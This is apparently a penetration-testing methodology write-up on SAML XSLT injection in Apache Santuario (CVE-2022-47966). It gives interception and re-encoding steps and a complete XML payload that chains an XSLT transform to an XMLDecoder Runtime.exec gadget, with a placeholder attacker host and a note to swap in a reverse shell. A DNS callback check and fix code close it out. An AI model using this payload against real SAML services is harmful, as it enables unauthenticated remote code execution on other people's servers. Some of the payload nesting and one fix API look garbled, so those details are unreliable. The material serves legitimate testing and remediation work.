# SAML XSLT Injection via xmlsec Transform Pipeline (CVE-2022-47966)

## Overview

W3C XML Signature permits XSLT transforms in verification pipeline. In Apache Santuario, attacker SAML with XSLT transform executes code **during signature verification** — before signature validated → pre-auth RCE on affected configs.

CVE-2014-0107 bypass: `xalan:content-handler=com.sun.beans.decoder.DocumentHandler` routes XSLT output to `XMLDecoder.readObject()` — Java deserialization gadget — bypassing `secure-processing`.

Affects: ManageEngine (CVE-2022-47966), any Java app using Apache Santuario without `secureValidation`.

## Indicators of Vulnerability

- SAML SSO with server-side Java processing
- Apache Santuario below 2.3.0, or `secureValidation` not configured
- ManageEngine product with pre-October 2022 patches
- SAML SP doesn't configure `secure-processing` on XSLT transformer
- XSLT transforms in `CipherReference`, `KeyInfo/RetrievalMethod`, or XML Signature `References` not rejected

## Exploitation Methodology

XSLT injection locations with different pre/post-auth requirements:

| Location | Condition | Notes |
|---|---|---|
| XML Signature `References` | Always exploitable | Post-auth after xmlsec 1.4.2 |
| XML Signature `KeyInfo/RetrievalMethod` | Server resolves key from input | Bypass in xmlsec < 2.2.3 and < 2.1.7 |
| XML Encryption `CipherReference` | Server decrypts SAMLResponse | Pre-auth on affected versions |
| XML Encryption `KeyInfo in EncryptedKey` | Server decrypts SAMLResponse | Bypass in xmlsec < 2.2.3 and < 2.1.7 |

**Steps:**
1. Intercept SAML POST to SP using proxy (Caido + SAML Raider extension).
2. Base64-decode `SAMLResponse` parameter.
3. Inject XSLT transform payload into applicable location.
4. Re-encode and forward.
5. If vulnerable, XSLT executes during signature verification — before any validation of authenticity.

## Example Requests and Responses

### SAML XSLT Injection Payload (CipherReference vector — pre-auth)

```xml
<!-- Inject within SAMLResponse XML, in encrypted assertion's CipherData -->
<xenc:CipherData>
  <xenc:CipherReference URI="#_8e8dc5f69a98cc4c1ff3427e5ce34606fd672f91e6">
    <xenc:Transforms>
      <dsig:Transforms>
        <!-- XSLT transform injected into signature verification pipeline -->
        <dsig:Transform Algorithm="http://www.w3.org/TR/1999/REC-xslt-19991116">
          <xsl:stylesheet version="1.0"
              xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
            <xsl:output method="xml"
                xalan:content-handler="com.sun.beans.decoder.DocumentHandler"
                xalan:entities="http://attacker.example.com/evil.bin"
                xmlns:xalan="http://xml.apache.org/xalan"/>
            <!-- CVE-2014-0107: xalan:content-handler routes output to XMLDecoder -->
            <xsl:template match="/">
              <!-- XMLDecoder gadget payload -->
              <java version="1.4.0" class="java.beans.XMLDecoder">
                <object class="java.lang.Runtime" method="getRuntime">
                  <void method="exec">
                    <string>calc</string>  <!-- replace with reverse shell -->
                  </void>
                </object>
              </java>
            </xsl:template>
          </xsl:stylesheet>
        </dsig:Transform>
      </dsig:Transforms>
    </xenc:CipherReference>
  </xenc:CipherData>
```

### Via Caido + SAML Raider

```
1. Install SAML Raider extension in Caido.
2. Intercept SAML POST to SP's ACS endpoint.
3. In SAML Raider tab, Base64-decode SAMLResponse.
4. Locate CipherData/CipherReference element.
5. Inject XSLT transform block.
6. Re-encode and forward.
7. Monitor server for command execution (DNS callback, HTTP request, etc.).
```

### Manual Encoding

```bash
# Decode captured SAMLResponse
echo "<BASE64_SAML_RESPONSE>" | base64 -d > saml_decoded.xml

# Edit to inject XSLT transform payload

# Re-encode
base64 -w 0 saml_decoded.xml > saml_encoded.txt
```

### Fix — Enable secureValidation

```java
// Option 1: System property
System.setProperty("org.jcp.xml.dsig.secureValidation", "true");

// Option 2: XMLSignature API (xmlsec 2.x)
XMLSignature.setSignatureAlgorithmThrottle(true);

// Option 3: Update Apache Santuario to 2.3.0+
// <dependency>
//   <groupId>org.apache.santuario</groupId>
//   <artifactId>xmlsec</artifactId>
//   <version>2.3.0</version>
// </dependency>
```

## Validation

- Use DNS callback payload (`nslookup attacker.example.com`) to confirm XSLT execution without full reverse shell.
- Demonstrate pre-auth impact by sending crafted SAML without valid user session.
- Confirm execution before signature validation by using entirely unsigned/invalid SAML response — if payload executes, injection fires during verification pipeline.

## Key Takeaways

- XSLT transforms permitted by W3C XML Signature spec but are significant attack surface — must be disabled in SAML processing pipelines.
- CVE-2014-0107: `xalan:content-handler=com.sun.beans.decoder.DocumentHandler` routes XSLT output to `XMLDecoder` — known Java deserialization RCE gadget — bypassing `secure-processing`.
- `CipherReference` vector is pre-auth on affected ManageEngine versions — no session or credentials required.
- SAML signature verification occurs after XSLT transforms applied — transforms execute before signature validated → unsigned attacker-supplied SAML is dangerous.
- Affected: Apache Santuario below 2.3.0 without `secureValidation`; ManageEngine products using pre-October 2022 xmlsec.
- Fix: update to 2.3.0+, enable `secureValidation`, configure `secure-processing` on all XSLT transformers in SAML processing.
